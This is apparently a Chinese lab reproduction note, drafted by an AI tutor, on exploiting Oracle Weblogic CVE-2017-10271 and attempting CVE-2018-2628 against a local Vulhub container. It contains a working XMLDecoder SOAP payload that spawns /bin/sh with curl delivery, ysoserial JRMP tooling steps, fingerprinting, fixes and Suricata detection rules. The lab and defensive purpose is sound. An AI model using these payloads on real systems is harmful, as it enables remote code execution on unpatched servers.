# Weblogic WLS Web Services 反序列化 RCE（CVE-2017-10271）

> D19（2026-12-30）复现笔记，**陪练起草，用户还没读**。状态：CVE-2017-10271 RCE 已打通（root，payload 用户亲手发，四发对照）；T3 协议消息格式白盒核实（收发两端字节码）；**CVE-2018-2628 未打通**，原因已查清，留待续。
> 原始证据在 [raw/](raw/)，索引见 [raw/evidence.md](raw/evidence.md)；脚本在 [raw/scripts/](raw/scripts/)；原理问答见 [notes/2026-12-30-weblogic-问答.md](../../notes/2026-12-30-weblogic-问答.md)。
> 选靶经过：计划写的是「Weblogic 反序列化」，本地 vulhub 没有 CVE-2015-4852，选了 CVE-2018-2628 的镜像；T3 那条路没打通，改打同一台机器上的 wls-wsat（10271），打通了。

## 1. 环境

| 项 | 值 | 证据 |
|---|---|---|
| 靶场 | Vulhub `weblogic/CVE-2018-2628`，镜像 `vulhub/weblogic:10.3.6.0-2017`（4.5 GB，本地已有），容器 `cve-2018-2628-weblogic-1`，宿主端口 **7001** | — |
| Weblogic 版本 | **10.3.6.0**（T3 握手自报，与镜像 tag 一致） | [raw/02-t3hello.txt](raw/02-t3hello.txt) |
| JDK | **1.6.0_45**（`/root/jdk/jdk1.6.0_45`） | [raw/container-landing.txt](raw/container-landing.txt) |
| 启动方式 | 1 号进程 `/bin/sh …/startWebLogic.sh`，Java 进程以 **root** 运行，`-Xms256m -Xmx512m` | [raw/container-landing.txt](raw/container-landing.txt) |
| 补丁档位 | 镜像 tag `10.3.6.0-2017`。**矛盾点**：10271 是 2017-07 CPU 修的，这个镜像按理应该已经修了，实际还能打通。容器内补丁清单没查到（`patch_wls1036` 下没有 inventory），档位到底含不含 10271 的修复**待验证** | [raw/container-landing.txt](raw/container-landing.txt) |
| 攻击机 | Kali `192.168.56.103`，JDK 25 默认 / 21 备选（无 8），访问 `http://192.168.56.1:7001` | — |

```bash
cd D:\Dev\vulhub\weblogic\CVE-2018-2628 && docker compose up -d   # 1~4 分钟，/console 回 200/302 即就绪
```

## 2. 指纹

分三层，每层各有一条证据，**今天全部实测**：

| 层 | 证据 | 原始输出里的那一句 | 能定 | 不能定 |
|---|---|---|---|---|
| 是 Java 容器 | `X-Powered-By` 头 | 每条 HTTP 响应都带 `X-Powered-By: Servlet/2.5 JSP/2.1` | Servlet 2.5 一代的 Java 容器 | 是哪家——这个头是 Servlet 规范的建议写法，别的容器也可能发（**陪练的记忆，今天没验**） |
| 是 Weblogic | 404 错误页格式 | `GET /` → `Error 404--Not Found`，正文引 **RFC 2068** | Weblogic（这个双横线格式独有） | 版本号（页面上没有） |
| 是 Weblogic | 管理台 cookie | `GET /console/` → 302，`Set-Cookie: ADMINCONSOLESESSION=…` | Weblogic，且管理台开着 | 版本号（值是随机串） |
| **哪个版本** | **T3 握手** | 发 `t3 12.2.1\nAS:255\nHL:19\nMS:10000000\n\n`，回 `HELO:10.3.6.0.false\nAS:2048\nHL:19\n\n` | **精确版本 10.3.6.0** | — |

两个要点：

1. **HTTP 层从头到尾不发 `Server:` 头**。今天翻了两个页面（404 页、登录页 `LoginForm.jsp`），页面上也没有版本号。版本号只能从 T3 拿——这是 B 块出题答错的那道，详见 notes。
2. **7001 一个端口同时跑 HTTP 和 T3**：发 HTTP 请求它回 HTTP，发 `t3` 握手它回 `HELO`，同一个监听口。这意味着「关 T3」不是关端口，是改协议过滤配置（见第 4 节）。

指纹脚本（Python，纯 socket，用户亲手写的第一版在 [raw/scripts/t3hello.py](raw/scripts/t3hello.py)）。`HELO` 应答里 `.false` 后缀的含义、`AS` / `HL` / `MS` 的准确语义**没查证**，标待验证；只确认了行为：我们发 `AS:255` 它回 `AS:2048`（它自己的值，不是回显），`HL:19` 两边一致。

执行表写的 `X-Powered-By` 只能到第一层；`/console` 到第二层；**两条都不给版本号**。版本要 T3。

## 3. 利用

### 3.1 CVE-2017-10271：XMLDecoder（已打通）

入口 `POST /wls-wsat/CoordinatorPortType`（WS-AT 服务端点，实现类 `weblogic.wsee.wstx.wsat.v10.endpoint.CoordinatorPortTypePortImpl`，`GET` 可见服务信息页，[raw/06-wls-wsat.txt](raw/06-wls-wsat.txt)）。它对 SOAP 头里的 `<work:WorkContext>` 用 `java.beans.XMLDecoder` 解码——XML 描述什么对象、调什么方法，服务端就照做。

**四发对照**（前三发失败、第四发打通，payload 用户亲手发）：

| # | 写法 | 服务端反应 | 卡点 | 证据 |
|---|---|---|---|---|
| 1 | `<object class="ProcessBuilder">`，`<void method="start"/>` 在 `</object>` **外** | 日志 `NoSuchMethodException: <unbound>=XMLDecoder.start()` | `<void method>` 调的是**最近一层包着它的对象**的方法；start 甩在外面，没有绑定对象 | [raw/container-logs.txt](raw/container-logs.txt) 第 277 行 |
| 2 | start 挪进 `<object>` 内，数组 1 个元素 `"touch /tmp/d19-success"` | 日志 `IOException: Cannot run program "touch /tmp/d19-success": error=2` | `start()` 绑上了，进程**真的起了**，但 `ProcessBuilder` 不做 shell 解析，整串当成一个文件名 | [raw/container-logs.txt](raw/container-logs.txt) 第 279 行 |
| 3 | 数组拆 3 个：`/bin/sh -c "touch …"` | HTTP 500，`ClassCastException: ProcessBuilder cannot be cast to String`，抛在 `WorkContextXmlInputAdapter.readUTF:111` | **`<object>` 有返回值**；`readUTF` 第一步 `readObject()` 再 cast String（读 entry 名字），拿到 ProcessBuilder 就炸，解码在 `start()` 之前中断 | 对话里的 Fault 堆栈 |
| 4 | 标签 `object` → **`void`**，其余不动 | **落地**：`/tmp/d19-success`，0 字节，`root:root`，mtime `10:51:05.912 UTC`；HTTP 应答 `Date: 10:51:05 GMT`，同一秒 | — | [raw/container-landing.txt](raw/container-landing.txt)、[raw/07-wls-wsat-post.txt](raw/07-wls-wsat-post.txt) |

第 3 → 4 行唯一变量是标签：**`<void>` 返回 null，null 能 cast 成任何引用类型，`readUTF` 放行；`start()` 作为解析副作用执行**。第 4 发的 500（`ArrayIndexOutOfBoundsException`，抛在 `ObjectHandler.dequeueResult`）是 `readUTF` 还想再弹一个结果、队列空了——**发生在 `start()` 之后**，不是失败信号。

打通的 payload（[raw/07-xmldecoder-payload.xml](raw/07-xmldecoder-payload.xml)）：

```xml
<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/">
  <soapenv:Header>
    <work:WorkContext xmlns:work="http://bea.com/2004/06/soap/workarea/">
      <java version="1.4.0" class="java.beans.XMLDecoder">
        <void class="java.lang.ProcessBuilder">
          <array class="java.lang.String" length="3">
            <void index="0"><string>/bin/sh</string></void>
            <void index="1"><string>-c</string></void>
            <void index="2"><string>touch /tmp/d19-success</string></void>
          </array>
          <void method="start"/>
        </void>
      </java>
    </work:WorkContext>
  </soapenv:Header>
  <soapenv:Body/>
</soapenv:Envelope>
```

发送：`curl -sS -i --max-time 15 -X POST -H 'Content-Type: text/xml' --data-binary @/home/kali/pt/D19/07-xmldecoder-payload.xml http://192.168.56.1:7001/wls-wsat/CoordinatorPortType`

**判据三处**（盲 RCE，没有回显，HTTP 码不可信）：容器 `/tmp` 落地文件（`docker exec … ls -la /tmp/`）、容器日志（`docker logs`）、HTTP 应答里的 Fault 堆栈。前两发靠日志定位、第三发靠 Fault 堆栈定位，三处都要看。

### 3.2 CVE-2018-2628：T3 反序列化（**未打通**）

两发都失败，死因已查清——**不是黑名单，是消息格式**。

| # | payload | 服务端死法 | 证据 |
|---|---|---|---|
| 1 | 裸 ysoserial `JRMPClient`（exploit-db 44553 骨架） | `ClassCastException: com.sun.proxy.$Proxy57 cannot be cast to weblogic.rjvm.ClassTableEntry`，抛在 `MsgAbbrevInputStream.readClassDescriptor:405` | [raw/03-exploit-jrmpclient.txt](raw/03-exploit-jrmpclient.txt)、[raw/container-logs.txt](raw/container-logs.txt) 第 228 行 |
| 2 | tdy218 fork `JRMPClient3`（`StreamMessageImpl` 包装） | `IllegalStateException: unread block data`，抛在 `defaultReadFields` | [raw/05-exploit-jrmpclient3.txt](raw/05-exploit-jrmpclient3.txt)、[raw/container-logs.txt](raw/container-logs.txt) 第 258 行 |

两发都没有回连（JRMPListener 全程无新行）、没有落地。

**T3 消息格式**（白盒，字节码见 raw/，行号对应 `05-inbound-javap.txt` / `05-outbound-javap.txt`）：

- 接收端 `MsgAbbrevInputStream.readClassDescriptor()` 是**无分支直线代码**：`readImmutable() → checkcast ClassTableEntry → return .descriptor`。没有「内联描述符」的兜底路径。
- `readImmutable()` = `readLength()` 取一个整数 N → 到 `InboundMsgAbbrev.getAbbrev()` 的队列里取对象。也就是说：**T3 流里类描述符的位置上写的不是描述符，是「去队列取第 N 项」的指针**；真正的描述符（包成 `ClassTableEntry`）排在消息头部的队列段里。
- 发送端 `MsgAbbrevOutputStream.writeClassDescriptor()` 对称：`new ClassTableEntry(desc, annotation) → writeImmutable(cte)`；`writeImmutable` = `immutableNum++ → writeLength(immutableNum) → abbrevs.addAbbrev(cte)`。

ysoserial 吐的是标准 Java 序列化流（描述符内联在对象前面），塞进 T3 的位置上就对不上号：第 1 发在读第 1 个描述符就撞上代理对象；第 2 发 `StreamMessageImpl` 自己的描述符位置同样错位，死在读字段。**要打通得按 T3 格式重写整条流**，这次没做，留待续。

两处已排除的别的原因：hex 骨架抄写错误（移植版和原版逐字节 diff 一致）；`StreamMessageImpl` 版本错位（容器里的 SUID `7748687583664395357` 和 fork 打包的一致）。

### 3.3 攻击侧的工具链（踩坑记录）

- **ysoserial 在现代 JDK 上要 JPMS 解封**。Kali 只有 JDK 21/25，`JAVA_TOOL_OPTIONS` 里写 `--add-opens=…=ALL-UNNAMED`——**必须等号形式**，空格形式 JVM 报 `Unrecognized option` 起不来。完整串见 [raw/scripts/env.sh](raw/scripts/env.sh)。
- **`JRMPClient2` 在 JDK ≥ 15 上生成不出来**：它引用的 `java.rmi.activation.Activator` 整包在 JDK 15 被移除（JEP 407），exports/opens 救不了，是类不存在。要生成得有 JDK ≤ 14。
- `CommonsCollections1` 生成要额外 `--add-opens=java.base/sun.reflect.annotation=ALL-UNNAMED`（是 opens 不是 exports）。
- `JRMPListener`（`ysoserial.exploit.JRMPListener 1099 CommonsCollections1 'touch …'`）在 java 25 上能起。
- exploit-db 44553 是 Python 2（`.decode('hex')`），移植到 py3 改三处（`bytes.fromhex`、`len//2`、`hexlify().decode()`），移植版在 [raw/scripts/exploit-44553-py3.py](raw/scripts/exploit-44553-py3.py)。
- Kali 直连 GitHub 不通，jar 从宿主走代理下载再 `copyto` 进去。

## 4. 修复

| 方案 | 内容 | 管什么 | 这个靶场能不能验 |
|---|---|---|---|
| 打补丁（根治） | Oracle CPU Jul 2017（10271）和 Apr 2018（2628）及以后的补丁 | 两个洞都堵 | 不能，镜像钉死 |
| 删 wls-wsat | 删掉 `wls-wsat` 应用的 war 包或目录（不用的组件直接拆） | **只堵 10271** | 不能，要改镜像 |
| 关 T3 | 在 Console 的连接过滤器里只放行可信来源，或禁用 T3 协议 | **只堵 T3 反序列化入口 + 版本探测**；对 10271（走 HTTP）**没用** | 不能，要改配置重启 |
| 网络层 | 7001 不对公网开，T3 端口和 HTTP 管理口分离 | 两个都管 | 不涉及 |

**「打补丁 + 关 T3」各管一段，不重叠**——这是今天分层指纹的直接推论：10271 走 HTTP 7001，关 T3 碰不到它。两条都得做。**以上是这个靶场验不了的，只有结论没有实验**，标待验证。

## 5. 检测

以下行号对应 [raw/container-logs.txt](raw/container-logs.txt)（280 行，取于打通之后、B 块之前）：

| 日志原文（节选） | 行号 | 说明什么 |
|---|---|---|
| `ClassCastException: … cannot be cast to weblogic.rjvm.ClassTableEntry` | 228、238 | **有人在往 T3 塞标准序列化流**。成功失败都留这条 |
| `IllegalStateException: unread block data` | 258、268 | 同上，另一种格式错位 |
| `NoSuchMethodException: <unbound>=XMLDecoder.start()` | 277 | **有人在试 wls-wsat 的 XMLDecoder**，payload 写错了 |
| `IOException: Cannot run program "…"` | 279 | **试了，进程起来了但命令没找到**——说明 XMLDecoder 解码已经走到了 `start()`，离打通只差一步 |
| 10271 打通的那一发（`ArrayIndexOutOfBoundsException`） | **容器日志里没有** | 只在 HTTP 应答的 Fault 里回了客户端。**盲 RCE 打成时，服务端日志可能是干净的** |

最后一条是检测的盲区：这个端点把异常回给客户端、不写容器日志。**不能只靠 `docker logs` 判有没有被打过**，要配合：`/tmp` 下陌生文件、`java` 进程下的异常子进程（`sh`）、以及网络侧对 `POST /wls-wsat/` 带 `<work:WorkContext>` + `<java` 的请求告警。

网络侧规则示意，没在环境里跑过：

```
alert http any any -> $HOME_NET any -> (msg:"Weblogic wls-wsat XMLDecoder RCE"; \
  flow:to_server,established; content:"/wls-wsat/"; http_uri; content:"WorkContext"; http_client_body; \
  content:"<java"; http_client_body; classtype:attempted-admin; sid:1000002; rev:1;)

alert tcp any any -> $HOME_NET 7001 (msg:"Weblogic T3 handshake"; \
  flow:to_server,established; content:"t3 "; depth:3; classtype:attempted-recon; sid:1000003; rev:1;)
```

T3 握手规则是双刃剑：合法的 Weblogic 集群通信、客户端也走 T3，内网里会有误报；对外网口上出现 `t3` 才是强信号。

## 复现时间线（UTC，北京时间加 8 小时）

- 05:18 基线 `GET /`：404，Weblogic 默认错误页
- T3 握手：`HELO:10.3.6.0.false`
- 09:38 T3 第 1 发（JRMPClient）：ClassCastException，两条（脚本发了两遍）
- 09:50 T3 第 2 发（JRMPClient3）：unread block data
- 10:25 `GET /wls-wsat/CoordinatorPortType`：200 服务信息页，入口在
- 10:3x 10271 第 1 发：`<unbound>=XMLDecoder.start()`
- 10:39 10271 第 2 发：`Cannot run program "touch /tmp/d19-success"`
- 10271 第 3 发：500，`ProcessBuilder cannot be cast to String`
- **10:51:05 10271 第 4 发：`/tmp/d19-success` 落地，root，与响应同秒**
- 11:08 `GET /console/login/LoginForm.jsp`：200，无 `Server:` 头，页面无版本号
- 11:13 容器取证

## 待验证和没做的分支

- 容器内补丁档位：镜像 tag `10.3.6.0-2017`，到底打了哪些 CPU 没查到（`patch_wls1036` 下没有 inventory）。10271 是 2017-07 修的、镜像 tag 是 2017，按理该修了却还能打通，这个矛盾没解释
- T3 `HELO` 应答里 `.false` 的含义、`AS` / `HL` / `MS` 的语义
- **CVE-2018-2628 留待续**：按 T3 格式重写 ysoserial 流（图纸：第 3.2 节三份字节码）；或者拉一个 JDK 8 生成 `JRMPClient2` 再试——但两发失败的根因是格式不是类，换了类大概率还是撞同一堵墙，**先解决格式**
- 第 3 发 10271 的 Fault 堆栈只在对话里，没存文件（`tee` 被第 4 发覆盖了）
- 升级后的修复验证；回显式 payload；`JRMPClient3` 以外的其他包装类
- 修复四条都是结论没有实验

## 更正记录

1. **陪练预期 T3 第 1 发「会被黑名单拦」——错**。实际死在消息格式，堆栈里没有任何过滤类。根因是没先读接收端代码就下了判断，和 D18 同一个毛病。
2. **陪练给 10271 第 1 发的 XML 把 `<void method="start"/>` 写在 `</object>` 外面**——自己讲的「void 绑最近一层对象」这条规则，写 payload 时没遵守。
3. **陪练第 1、2、3 发都用了 `<object class=…>`**，第 4 发才对照 vulhub 官方 payload 换成 `<void class=…>`。早该先对照官方 payload 再自己写。
4. **陪练说 curl 用 `--data-binary @~/pt/…`**——`~` 在 `@` 后面不被 shell 展开，curl 找不到文件。应写绝对路径或 `@$HOME/…`。
5. **陪练移植 tdy218 的 poc 留了一个 py3 bug**（对 `str` 调 `.decode`），在 checkVulResult 崩了。不影响发送，但当时的 Fault 堆栈没拿到。
